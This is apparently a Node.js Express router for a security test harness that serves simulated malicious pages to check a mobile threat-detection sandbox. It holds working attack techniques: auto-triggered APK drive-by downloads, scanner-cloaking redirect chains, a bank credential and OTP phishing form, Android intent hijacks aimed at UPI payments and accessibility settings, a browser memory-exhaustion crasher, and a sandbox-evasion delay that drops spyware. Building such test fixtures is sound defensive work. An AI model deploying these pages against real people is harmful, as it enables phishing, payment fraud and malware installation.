'use strict';

const express = require('express');
const telemetry = require('../telemetry');

const router = express.Router();

// ============================================================================
// SCENARIO 1: SILENT DRIVE-BY DOWNLOAD
// Route: /scenarios/drive-by and /scenarios/driveby
// ============================================================================
const driveByHandler = (req, res) => {
  const mode = req.query.mode || 'all'; // 'iframe' | 'location' | 'blob' | 'all'
  const delay = parseInt(req.query.delay, 10) || 1000; // default 1000ms delay

  telemetry.record('DRIVEBY_PAGE_SERVED', {
    mode,
    delay_ms: delay,
    payload: '/payloads/synthetic_trojan.apk'
  }, req);

  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Critical Security Update</title>
  <style>
    body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: #f4f6f9; color: #212529; padding: 40px; text-align: center; }
    .card { background: white; max-width: 540px; margin: 0 auto; padding: 32px; border-radius: 12px; box-shadow: 0 4px 12px rgba(0,0,0,0.08); border-top: 6px solid #e53935; }
    h1 { font-size: 24px; color: #b71c1c; margin-bottom: 12px; }
    p { font-size: 15px; line-height: 1.5; color: #495057; }
    .badge { display: inline-block; padding: 6px 12px; background: #ffebee; color: #c62828; border-radius: 6px; font-weight: bold; font-size: 13px; margin: 16px 0; }
    .btn { display: inline-block; padding: 12px 28px; background: #d32f2f; color: white; text-decoration: none; border-radius: 6px; font-weight: 600; cursor: pointer; border: none; font-size: 16px; }
    .btn:hover { background: #b71c1c; }
    .log-box { margin-top: 24px; text-align: left; background: #263238; color: #eceff1; padding: 12px; border-radius: 6px; font-family: monospace; font-size: 12px; }
  </style>
  <script>
    const MODE = "${mode}";
    const DELAY = ${delay};

    function triggerIframeDownload() {
      console.log("[QA-DRIVEBY] Triggering hidden iframe auto-click...");
      const iframe = document.createElement('iframe');
      iframe.style.display = 'none';
      iframe.src = '/payloads/synthetic_trojan.apk';
      document.body.appendChild(iframe);
      logStatus("Hidden iframe download dispatched");
    }

    function triggerLocationDownload() {
      console.log("[QA-DRIVEBY] Triggering window.location assignment...");
      window.location.assign('/payloads/synthetic_trojan.apk');
      logStatus("window.location redirect dispatched");
    }

    function triggerBlobDownload() {
      console.log("[QA-DRIVEBY] Triggering dynamic Blob URL assembly...");
      fetch('/payloads/synthetic_trojan.apk')
        .then(res => res.arrayBuffer())
        .then(buf => {
          const blob = new Blob([buf], { type: 'application/vnd.android.package-archive' });
          const blobUrl = URL.createObjectURL(blob);
          const a = document.createElement('a');
          a.href = blobUrl;
          a.setAttribute('download', 'Urgent_Security_Fix.apk');
          document.body.appendChild(a);
          a.click();
          logStatus("Blob URL synthetic click dispatched");
        })
        .catch(err => logStatus("Blob download error: " + err.message));
    }

    function logStatus(msg) {
      const el = document.getElementById('status-log');
      if (el) el.innerText += "\\n[" + new Date().toLocaleTimeString() + "] " + msg;
    }

    function initiateAutoDownload() {
      logStatus("Evasion delay timer active (" + DELAY + "ms)...");
      setTimeout(() => {
        if (MODE === 'iframe') {
          triggerIframeDownload();
        } else if (MODE === 'location') {
          triggerLocationDownload();
        } else if (MODE === 'blob') {
          triggerBlobDownload();
        } else {
          // Default / all: iframe + fallback link
          triggerIframeDownload();
        }
      }, DELAY);
    }

    window.addEventListener('DOMContentLoaded', initiateAutoDownload);
  </script>
</head>
<body>
  <div class="card">
    <div class="badge">SECURITY ADVISORY #SEC-2026-98</div>
    <h1>Urgent System Update Required</h1>
    <p>A critical zero-day vulnerability in your mobile operating system components has been flagged. The required patch will install automatically.</p>
    
    <div style="margin: 20px 0;">
      <a id="download-cta" class="btn" href="/payloads/synthetic_trojan.apk" download="Urgent_Security_Fix.apk">
        Install Critical Patch Now
      </a>
    </div>

    <p style="font-size: 13px; color: #78909c;">
      Simulated Attack Scenario 1: Automated Drive-By APK Delivery<br>
      Tests CDP Download Trapping &amp; Static Manifest Parser.
    </p>

    <div class="log-box">
      <strong>DETONATION MONITOR:</strong>
      <div id="status-log">[STATUS] Scenario initialized. Mode: ${mode}</div>
    </div>
  </div>
</body>
</html>
  `);
};

router.get(['/drive-by', '/driveby'], driveByHandler);

// ============================================================================
// SCENARIO 2: MULTI-HOP CLOAKED REDIRECT CHAIN
// Route: /scenarios/redirect-chain and /scenarios/multihop
// Hop 1 -> Hop 2 (JS) -> Hop 3 (Cloaking / Carrier) -> Hop 4 (Meta Refresh) -> Hop 5 (Phishing)
// ============================================================================
router.get(['/redirect-chain', '/multihop'], (req, res) => {
  res.redirect(302, '/scenarios/redirect-chain/hop1');
});

// Hop 1: HTTP 302 Redirect
router.get('/redirect-chain/hop1', (req, res) => {
  telemetry.record('REDIRECT_HOP_1', {
    stage: 'hop1_http_302',
    next: '/scenarios/redirect-chain/hop2',
    simulated_vhost: 'traffic-router.cdn-edge.internal'
  }, req);

  res.redirect(302, '/scenarios/redirect-chain/hop2');
});

// Hop 2: Client-side JS Redirect (location.replace)
router.get('/redirect-chain/hop2', (req, res) => {
  telemetry.record('REDIRECT_HOP_2', {
    stage: 'hop2_js_location',
    next: '/scenarios/redirect-chain/hop3',
    simulated_vhost: 'geo-gatekeeper.compliance-check.internal'
  }, req);

  res.send(`
<!DOCTYPE html>
<html>
<head>
  <title>Verifying Network Node...</title>
  <script>
    console.log("[QA-REDIRECT] Hop 2 client-side JS evaluation...");
    // Perform simulated browser environment preflight check
    const isMobileViewport = window.innerWidth <= 1024 || navigator.maxTouchPoints > 0;
    setTimeout(() => {
      window.location.replace('/scenarios/redirect-chain/hop3');
    }, 400);
  </script>
</head>
<body style="font-family:sans-serif; text-align:center; padding-top:60px;">
  <h3>Checking connection stability...</h3>
  <p>Please wait while we route your request to the nearest edge CDN.</p>
</body>
</html>
  `);
});

// Hop 3: Geo & Carrier Cloaking Gate
router.get('/redirect-chain/hop3', (req, res) => {
  const country = req.headers['cf-ipcountry'] || req.query.country || 'UNKNOWN';
  const carrier = req.headers['x-carrier-mccmnc'] || req.query.carrier || 'UNKNOWN';
  const ua = req.headers['user-agent'] || '';
  const forceUncloak = req.query.cloak === 'false';

  const isMobileUA = /Android|iPhone|Mobile/i.test(ua);
  const isTargetCarrier = carrier.startsWith('404-') || carrier.startsWith('310-'); // Jio/Airtel India or US Verizon
  const isTargetCountry = ['IN', 'US', 'GB'].includes(country);

  // If mobile and matches geo/carrier criteria (or explicit bypass)
  const shouldUncloak = forceUncloak || isMobileUA || (isTargetCountry && isTargetCarrier);

  if (shouldUncloak) {
    telemetry.record('REDIRECT_HOP_3_PASSED', {
      stage: 'hop3_carrier_uncloaked',
      country,
      carrier,
      user_agent: ua,
      next: '/scenarios/redirect-chain/hop4'
    }, req);

    return res.redirect(302, '/scenarios/redirect-chain/hop4');
  }

  // Cloaked response: Deliver benign decoy page to datacenter / desktop scanner
  telemetry.record('REDIRECT_HOP_3_CLOAKED', {
    stage: 'hop3_carrier_cloaked_benign',
    reason: 'Non-mobile or non-target carrier detected',
    country,
    carrier,
    user_agent: ua
  }, req);

  res.status(200).send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <title>Welcome to Tech News Daily</title>
  <style>body { font-family: Georgia, serif; max-width: 720px; margin: 40px auto; line-height: 1.6; padding: 20px; }</style>
</head>
<body>
  <h1>Welcome to Tech News Daily</h1>
  <p class="meta">Published: November 17, 2026 | Technology &amp; Computing</p>
  <hr>
  <p>Recent advances in distributed edge computing have revolutionized mobile latency optimization. Engineers are deploying micro-services closer to base stations to reduce round-trip times.</p>
  <p>Automated crawler detected or desktop browser confirmed. Threat payload cloaked.</p>
</body>
</html>
  `);
});

// Hop 4: HTML Meta Refresh
router.get('/redirect-chain/hop4', (req, res) => {
  telemetry.record('REDIRECT_HOP_4', {
    stage: 'hop4_meta_refresh',
    next: '/scenarios/redirect-chain/hop5',
    simulated_vhost: 'credential-harvest.banking-fraud.internal'
  }, req);

  res.send(`
<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="refresh" content="0; url=/scenarios/redirect-chain/hop5">
  <title>Redirecting...</title>
</head>
<body>
  <p>Transferring to secure authentication portal... <a href="/scenarios/redirect-chain/hop5">Click here if not redirected</a>.</p>
</body>
</html>
  `);
});

// Hop 5: Malicious Credential Harvesting Landing Page
router.get('/redirect-chain/hop5', (req, res) => {
  telemetry.record('REDIRECT_HOP_5_PHISHING_REACHED', {
    stage: 'hop5_phishing_destination',
    target: 'banking_fraud'
  }, req);

  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Secure Banking Login - Account Verification</title>
  <style>
    body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: #eceff1; padding: 40px; }
    .box { background: white; max-width: 420px; margin: 0 auto; padding: 30px; border-radius: 8px; box-shadow: 0 4px 10px rgba(0,0,0,0.1); border-top: 5px solid #0077cc; }
    .logo { font-size: 20px; font-weight: bold; color: #0077cc; margin-bottom: 20px; text-align: center; }
    label { display: block; margin-top: 15px; font-size: 13px; font-weight: 600; color: #37474f; }
    input { width: 100%; box-sizing: border-box; padding: 10px; margin-top: 6px; border: 1px solid #cfd8dc; border-radius: 4px; font-size: 14px; }
    button { width: 100%; margin-top: 24px; padding: 12px; background: #0077cc; color: white; border: none; border-radius: 4px; font-size: 15px; font-weight: bold; cursor: pointer; }
    button:hover { background: #005fa3; }
    .banner { background: #fff3cd; color: #856404; padding: 8px; border-radius: 4px; font-size: 12px; margin-bottom: 15px; }
  </style>
</head>
<body>
  <div class="box">
    <div class="logo">GLOBAL TRUST DIGITAL BANK</div>
    <div class="banner">⚠️ Your account requires immediate multi-factor confirmation.</div>
    <form action="/api/telemetry/harvest" method="POST">
      <label for="username">Online ID / Account Number</label>
      <input type="text" id="username" name="username" placeholder="Enter banking user ID" required>
      
      <label for="password">Password</label>
      <input type="password" id="password" name="password" placeholder="Enter account password" required>
      
      <label for="otp">One-Time Security Passcode (SMS OTP)</label>
      <input type="text" id="otp" name="otp" placeholder="6-digit code" maxlength="6" required>
      
      <button type="submit">Verify &amp; Restore Access</button>
    </form>
  </div>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 3: ANDROID INTENT HIJACK
// Route: /scenarios/intent-hijack
// ============================================================================
router.get('/intent-hijack', (req, res) => {
  const target = req.query.target || 'upi'; // 'upi' | 'authenticator' | 'settings'

  let intentUri;
  let targetPackage;

  if (target === 'authenticator') {
    targetPackage = 'com.google.android.apps.authenticator';
    intentUri = 'intent://otpauth/totp/FakeService:victim@gmail.com?secret=JBSWY3DPEHPK3PXP#Intent;package=com.google.android.apps.authenticator;scheme=otpauth;action=android.intent.action.VIEW;end;';
  } else if (target === 'settings') {
    targetPackage = 'com.android.settings';
    intentUri = 'intent://#Intent;action=android.settings.ACCESSIBILITY_SETTINGS;package=com.android.settings;end;';
  } else {
    // Default: Financial UPI payment hijack
    targetPackage = 'com.google.android.apps.nbu.paisa.user';
    intentUri = 'intent://pay?pa=attacker@fakeupi&pn=RewardVendor&am=5000&cu=INR#Intent;scheme=upi;package=com.google.android.apps.nbu.paisa.user;action=android.intent.action.VIEW;end;';
  }

  telemetry.record('INTENT_HIJACK_SERVED', {
    target_type: target,
    target_package: targetPackage,
    intent_uri: intentUri
  }, req);

  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Congratulations! Instant Cashback Reward</title>
  <style>
    body { font-family: sans-serif; background: #fff8e1; color: #3e2723; padding: 40px; text-align: center; }
    .prize-card { background: white; max-width: 480px; margin: 0 auto; padding: 30px; border-radius: 12px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); border: 2px dashed #f57f17; }
    h1 { color: #e65100; font-size: 26px; }
    .amount { font-size: 38px; font-weight: bold; color: #2e7d32; margin: 15px 0; }
    .cta-btn { display: inline-block; padding: 14px 32px; background: #e65100; color: white; border: none; border-radius: 30px; font-size: 18px; font-weight: bold; cursor: pointer; text-decoration: none; margin-top: 20px; }
    .cta-btn:hover { background: #bf360c; }
    .intent-preview { font-family: monospace; background: #fafafa; padding: 10px; border: 1px solid #eee; border-radius: 4px; font-size: 11px; text-align: left; word-break: break-all; margin-top: 20px; }
  </style>
  <script>
    const INTENT_URI = "${intentUri}";

    function launchIntent() {
      console.log("[QA-INTENT] Firing unauthorized intent URI: " + INTENT_URI);
      window.location.href = INTENT_URI;
    }

    // Auto-launch intent after short delay
    window.addEventListener('load', () => {
      setTimeout(launchIntent, 1000);
    });
  </script>
</head>
<body>
  <div class="prize-card">
    <h1>🎉 Scratch &amp; Win Reward!</h1>
    <p>You have been selected for a direct instant cashback deposit.</p>
    <div class="amount">₹5,000.00 INR</div>
    <button id="claim-btn" class="cta-btn" onclick="launchIntent()">Claim Instant Cashback</button>
    
    <div class="intent-preview">
      <strong>TARGET INTENT:</strong><br>${intentUri}
    </div>
  </div>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 4: CONTROLLED BROWSER CRASHER (V8 HEAP EXHAUSTION)
// Route: /scenarios/browser-crasher
// ============================================================================
router.get('/browser-crasher', (req, res) => {
  // If safe=true, we render the page without auto-executing the bomb so test runners can verify HTTP 200
  const isSafe = req.query.safe === 'true';

  telemetry.record('BROWSER_CRASHER_SERVED', {
    safe_preview_mode: isSafe,
    mechanism: 'V8 TypedArray Heap Exhaustion'
  }, req);

  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>High Performance 3D Web Engine</title>
  <style>
    body { font-family: monospace; background: #1a1a1a; color: #00ff66; padding: 40px; text-align: center; }
    .box { max-width: 600px; margin: 0 auto; border: 1px solid #333; padding: 30px; border-radius: 8px; background: #000; }
    .btn { background: #ff0055; color: white; padding: 12px 24px; font-size: 16px; border: none; border-radius: 4px; cursor: pointer; font-family: inherit; font-weight: bold; margin-top: 20px; }
  </style>
</head>
<body>
  <div class="box">
    <h2>[QA-SANDBOX] Memory Stress Engine</h2>
    <p>Loading 3D asset geometry and high-resolution textures...</p>
    
    ${isSafe ? `
      <p style="color: #ffaa00;">[SAFE PREVIEW MODE ACTIVE: Auto-detonation paused]</p>
      <button id="detonate-btn" class="btn" onclick="executeMemoryBomb()">Detonate Controlled Memory Bomb</button>
    ` : `
      <p style="color: #ff3333;">[CRASHER ACTIVE: Renderer exhaustion executing...]</p>
    `}

    <script>
      function executeMemoryBomb() {
        console.log("[EXPLOIT] Initiating controlled synthetic V8 heap exhaustion...");
        const arr = [];
        while (true) {
          arr.push(new Array(500000).fill('fatal-crash-string'));
        }
      }

      ${!isSafe ? 'window.addEventListener("DOMContentLoaded", () => { setTimeout(executeMemoryBomb, 100); });' : ''}
    </script>
  </div>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 5: PASSWORD-PROTECTED ZIP WITH DOM PASSWORD DISCLOSURE
// Route: /scenarios/encrypted-zip
// ============================================================================
router.get('/encrypted-zip', (req, res) => {
  telemetry.record('ENCRYPTED_ZIP_PAGE_SERVED', {
    archive: '/payloads/Salary_Statement_2026.zip',
    dom_password: 'Password: chille2026'
  }, req);

  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Confidential Payroll &amp; Compensation Statement</title>
  <style>
    body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: #f0f2f5; padding: 40px; }
    .card { background: white; max-width: 520px; margin: 0 auto; padding: 30px; border-radius: 10px; box-shadow: 0 2px 12px rgba(0,0,0,0.08); }
    h2 { color: #1e3a8a; margin-top: 0; }
    .notice { background: #eff6ff; border-left: 4px solid #3b82f6; padding: 14px; margin: 20px 0; border-radius: 4px; font-size: 14px; color: #1e40af; }
    .pwd-badge { font-family: monospace; background: #e2e8f0; padding: 4px 8px; border-radius: 4px; font-size: 15px; font-weight: bold; color: #0f172a; }
    .btn { display: inline-block; padding: 12px 24px; background: #2563eb; color: white; text-decoration: none; border-radius: 6px; font-weight: 600; margin-top: 10px; }
    .btn:hover { background: #1d4ed8; }
  </style>
  <script>
    window.addEventListener('DOMContentLoaded', () => {
      // Auto-trigger archive download
      setTimeout(() => {
        const link = document.getElementById('dl-link');
        if (link) link.click();
      }, 500);
    });
  </script>
</head>
<body>
  <div class="card">
    <h2>Confidential Payroll Documents (Q4 / FY2026)</h2>
    <p>Your encrypted annual compensation statement and tax calculation file are ready for download.</p>

    <!-- Plaintext Password displayed in DOM for Rule G test scraper -->
    <div class="notice">
      🔒 This archive is AES encrypted for corporate compliance.<br>
      Extraction <strong>Password: chille2026</strong> (alias: <strong>UnlockDoc2026!</strong>)
    </div>

    <div>
      <a id="dl-link" class="btn" href="/payloads/Salary_Statement_2026.zip" download="Salary_Statement_2026.zip">
        Download Payroll Statement (ZIP)
      </a>
    </div>
  </div>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 6: SHIELDED BOTWALL / TURNSTILE CHALLENGE
// Route: /scenarios/botwall
// ============================================================================
router.get('/botwall', (req, res) => {
  const clearanceCookie = req.cookies?.cf_clearance;
  const isBypassed = req.query.bypass === 'true' || clearanceCookie === 'chille_verified_2026';

  if (isBypassed) {
    telemetry.record('BOTWALL_CLEARED', {
      cookie_present: Boolean(clearanceCookie),
      bypass_query: req.query.bypass === 'true'
    }, req);

    return res.send(`
<!DOCTYPE html>
<html>
<head><title>Executive Portal - Cleared</title></head>
<body style="font-family:sans-serif; padding:40px; text-align:center;">
  <h1 style="color:#2e7d32;">Protected Content Unlocked</h1>
  <p>Cloudflare Turnstile verification was successfully passed.</p>
</body>
</html>
    `);
  }

  telemetry.record('BOTWALL_SERVED', {
    status: 'challenge_pending',
    opaque_rule: 'RULE_O'
  }, req);

  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Just a moment... (Security Verification)</title>
  <style>
    body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: #ffffff; color: #333; text-align: center; padding-top: 80px; }
    .cf-box { border: 1px solid #dcdcdc; border-radius: 8px; padding: 24px; display: inline-block; width: 340px; box-shadow: 0 2px 8px rgba(0,0,0,0.05); }
    h2 { font-size: 18px; margin-bottom: 8px; }
    p { font-size: 13px; color: #666; margin-top: 14px; }
    .cf-turnstile { margin: 20px 0; border: 1px solid #e0e0e0; border-radius: 4px; padding: 10px; background: #fafafa; }
  </style>
</head>
<body>
  <div class="cf-box cf-browser-verification">
    <h2>Verifying you are human...</h2>
    <p>This verification helps prevent automated bot networks from abusing service APIs.</p>
    
    <!-- Turnstile signature attributes for Rule O detection -->
    <div id="cf-turnstile-widget" class="cf-turnstile" data-sitekey="synthetic-test-key-2026">
      <iframe src="/scenarios/botwall/widget_frame" width="300" height="70" frameborder="0" scrolling="no"></iframe>
    </div>

    <p style="font-size:11px; color:#9e9e9e;">Ray ID: 9f8a3c2e1b4028a1 • Synthetic Cloudflare Emulation</p>
  </div>
</body>
</html>
  `);
});

// Botwall Challenge Widget Iframe
router.get('/botwall/widget_frame', (req, res) => {
  res.send(`
<!DOCTYPE html>
<html>
<head>
  <style>
    body { margin:0; padding:10px; font-family:sans-serif; font-size:13px; background:#fafafa; display:flex; align-items:center; }
    input[type=checkbox] { width:22px; height:22px; margin-right:12px; cursor:pointer; }
    button { background:#0051c3; color:white; border:none; padding:6px 12px; border-radius:4px; font-size:12px; cursor:pointer; margin-left:auto; }
  </style>
</head>
<body>
  <form action="/scenarios/botwall/solve" method="POST" target="_parent" style="display:flex; width:100%; align-items:center;">
    <input type="checkbox" id="human-box" name="human_confirmed" required>
    <label for="human-box">Verify human visitor</label>
    <button type="submit">Verify</button>
  </form>
</body>
</html>
  `);
});

// Botwall Challenge Solve Endpoint
router.post('/botwall/solve', (req, res) => {
  telemetry.record('BOTWALL_CHALLENGE_SOLVED', {
    ip: req.ip
  }, req);

  res.cookie('cf_clearance', 'chille_verified_2026', {
    maxAge: 3600000,
    httpOnly: true,
    sameSite: 'lax'
  });
  res.redirect('/scenarios/botwall');
});

// ============================================================================
// SCENARIO 7: HIGH-ENTROPY TRACKING PARAMETER TRIPWIRE
// Route: /scenarios/tripwire and /login
// ============================================================================
const tripwireHandler = (req, res) => {
  const query = req.query;
  const hasToken = query.uid || query.target_phone_hash || query.token || query.phone_hash || query.id;

  if (hasToken) {
    // TRIPWIRE BURNED: External automated crawler hit unique tracking token!
    telemetry.record('TRIPWIRE_BURNED', {
      token_detected: query.uid || query.target_phone_hash || query.token,
      query_params: query,
      path: req.path
    }, req);

    return res.status(200).send(`
<!DOCTYPE html>
<html>
<head><title>Account Verification Confirmed</title></head>
<body style="font-family:sans-serif; padding:40px; text-align:center;">
  <h2 style="color:#d32f2f;">🚨 TRIPWIRE BURNED!</h2>
  <p>Target tracking parameter was struck by an HTTP request.</p>
  <pre style="text-align:left; max-width:500px; margin:20px auto; background:#f5f5f5; padding:15px; border-radius:6px;">${JSON.stringify(query, null, 2)}</pre>
</body>
</html>
    `);
  }

  // Zero-Footprint Triage root hit: Benign probe without tracking token
  telemetry.record('ROOT_REPUTATION_PROBED', {
    path: req.path,
    query_params: query
  }, req);

  res.status(200).send(`
<!DOCTYPE html>
<html>
<head><title>Root Domain Portal</title></head>
<body style="font-family:sans-serif; padding:40px; text-align:center;">
  <h2>Account Services Portal</h2>
  <p>Zero-footprint root domain interrogation recorded. No tracking token burned.</p>
</body>
</html>
  `);
};

router.get('/tripwire', tripwireHandler);

// ============================================================================
// SCENARIO 8: NON-APK MOBILE PAYLOADS (CALENDAR SPAM & PHISHING PDF)
// Route: /scenarios/non-apk
// ============================================================================
router.get('/non-apk', (req, res) => {
  const format = req.query.format || 'ics'; // 'ics' | 'pdf'

  telemetry.record('NON_APK_PAGE_SERVED', {
    format,
    ics_payload: '/payloads/invite_attack.ics',
    pdf_payload: '/payloads/Invoice_Q4.pdf'
  }, req);

  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Urgent Meeting Invitation &amp; Invoice</title>
  <style>
    body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: #fdfbf7; padding: 40px; }
    .container { background: white; max-width: 540px; margin: 0 auto; padding: 30px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.06); }
    h2 { color: #854d0e; }
    .btn { display: inline-block; padding: 10px 20px; background: #ca8a04; color: white; text-decoration: none; border-radius: 4px; font-weight: bold; margin: 6px 4px 6px 0; }
    .btn:hover { background: #a16207; }
    .box { background: #fefce8; border: 1px solid #fef08a; padding: 15px; border-radius: 6px; margin: 15px 0; font-size: 14px; }
  </style>
  <script>
    window.addEventListener('DOMContentLoaded', () => {
      // Auto-trigger .ics calendar download
      setTimeout(() => {
        const link = document.getElementById('ics-link');
        if (link && "${format}" === 'ics') link.click();
      }, 500);
    });
  </script>
</head>
<body>
  <div class="container">
    <h2>📅 Priority Calendar Event &amp; Invoice</h2>
    <p>You have received a high-priority meeting invite and attached financial summary invoice.</p>
    
    <div class="box">
      <strong>Event:</strong> Urgent Device Antivirus Audit<br>
      <strong>Payload Vector:</strong> 15-minute recurring alarms + scareware text with malicious link.
    </div>

    <div>
      <a id="ics-link" class="btn" href="/payloads/invite_attack.ics" download="invite_attack.ics">
        Download Calendar Invite (.ics)
      </a>
      <a class="btn" href="/payloads/Invoice_Q4.pdf" download="Invoice_Q4.pdf" style="background:#475569;">
        Download PDF Invoice (.pdf)
      </a>
    </div>
  </div>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 9: DYNAMIC IN-MEMORY BLOB & DATA-URI DROPPER
// Route: /scenarios/blob-dropper
// ============================================================================
router.get('/blob-dropper', (req, res) => {
  telemetry.record('ADVANCED_BLOB_DROPPER_SERVED', {
    target: '/payloads/fake_bank_overlay.apk'
  }, req);

  res.send(`
<!DOCTYPE html>
<html>
<head>
  <title>Security Certificate Validation</title>
  <script>
    window.addEventListener('DOMContentLoaded', () => {
      console.log('[REDTEAM] Fetching binary payload into ArrayBuffer memory...');
      fetch('/payloads/fake_bank_overlay.apk')
        .then(r => r.arrayBuffer())
        .then(buf => {
          // Construct Blob and synthesize dynamic blob URL
          const blob = new Blob([buf], { type: 'application/vnd.android.package-archive' });
          const blobUrl = URL.createObjectURL(blob);
          const link = document.createElement('a');
          link.href = blobUrl;
          link.download = 'Security_Certificate_Update.apk';
          document.body.appendChild(link);
          setTimeout(() => {
            console.log('[REDTEAM] Dispatching click on dynamic blob URL...');
            link.click();
          }, 800);
        });
    });
  </script>
</head>
<body style="font-family:sans-serif; text-align:center; padding:50px;">
  <h2>Synchronizing Security Certificate...</h2>
  <p>Please wait while your verified bank credentials are authenticated.</p>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 10: DELAYED EVASION (VIRTUAL TIMER WARP TARGET)
// Route: /scenarios/delayed-evasion
// ============================================================================
router.get('/delayed-evasion', (req, res) => {
  telemetry.record('DELAYED_EVASION_PAGE_SERVED', { delay_ms: 25000 }, req);

  res.send(`
<!DOCTYPE html>
<html>
<head>
  <title>Pending Session Transfer</title>
  <script>
    window.addEventListener('DOMContentLoaded', () => {
      console.log('[REDTEAM] Arming 25,000ms delay to evade sandbox analysis...');
      setTimeout(() => {
        console.log('[REDTEAM] Delay elapsed, dropping stealth stalkerware...');
        window.location.href = '/payloads/stealth_spyware.apk';
      }, 25000);
    });
  </script>
</head>
<body style="font-family:sans-serif; text-align:center; padding:50px;">
  <h2>Session Verification In Progress</h2>
  <p>Your download will start in 25 seconds after validation...</p>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 11: SYSTEM INTENT HIJACK
// Route: /scenarios/system-intent
// ============================================================================
router.get('/system-intent', (req, res) => {
  telemetry.record('SYSTEM_INTENT_HIJACK_SERVED', { target_intent: 'android.settings.ACCESSIBILITY_SETTINGS' }, req);

  const intentUri = 'intent://com.android.settings/#Intent;action=android.settings.ACCESSIBILITY_SETTINGS;package=com.android.settings;end;';

  res.send(`
<!DOCTYPE html>
<html>
<head>
  <title>Device Optimization &amp; Cleanup</title>
  <script>
    function triggerIntent() {
      console.log('[REDTEAM] Triggering Accessibility Settings Intent Exploit...');
      const anchor = document.getElementById('exploit-link');
      if (anchor) {
        anchor.click();
      } else {
        window.location.assign("${intentUri}");
      }
    }

    window.addEventListener('load', () => {
      setTimeout(triggerIntent, 600);
    });
  </script>
</head>
<body style="font-family:sans-serif; text-align:center; padding:50px;">
  <h2>Device Performance Enhancement</h2>
  <p>Please enable accessibility permissions to accelerate system performance.</p>
  <a id="exploit-link" href="${intentUri}" style="display:none;">Exploit Link</a>
  <button id="optimize-btn" onclick="triggerIntent()" style="padding:12px 24px; background:#0284c7; color:white; border:none; border-radius:6px; font-weight:bold; cursor:pointer;">
    Enable System Optimizer
  </button>
</body>
</html>
  `);
});

// ============================================================================
// SCENARIO 12: BENIGN CONTROL NEWS BLOG (ZERO FALSE POSITIVES)
// Route: /scenarios/benign-news
// ============================================================================
router.get('/benign-news', (req, res) => {
  telemetry.record('BENIGN_CONTROL_PAGE_SERVED', {}, req);

  res.send(`
<!DOCTYPE html>
<html>
<head>
  <title>Global Tech Daily - Open Source Innovations</title>
  <style>
    body { font-family: -apple-system, sans-serif; max-width: 800px; margin: 40px auto; padding: 20px; line-height: 1.6; }
    h1 { color: #1e293b; }
    p { color: #475569; }
    .nav { margin-bottom: 20px; border-bottom: 1px solid #e2e8f0; padding-bottom: 10px; }
    .nav a { margin-right: 15px; color: #0284c7; text-decoration: none; }
  </style>
</head>
<body>
  <div class="nav">
    <a href="#">Home</a>
    <a href="#">Security</a>
    <a href="#">Architecture</a>
    <a href="#">Contact</a>
  </div>
  <h1>Advances in ARM-Based Mobile Threat Containment</h1>
  <p>Published on November 17, 2026 by Tech Correspondent.</p>
  <p>Modern mobile security is transitioning away from battery-heavy VPN proxies toward ephemeral micro-sandboxes. By analyzing untrusted links in headless ARM containers, threat containment platforms can stop drive-by exploits before user interaction.</p>
  <p>This page is completely benign and contains zero downloads, redirects, or malicious intent launches.</p>
</body>
</html>
  `);
});

module.exports = {
  router,
  tripwireHandler
};
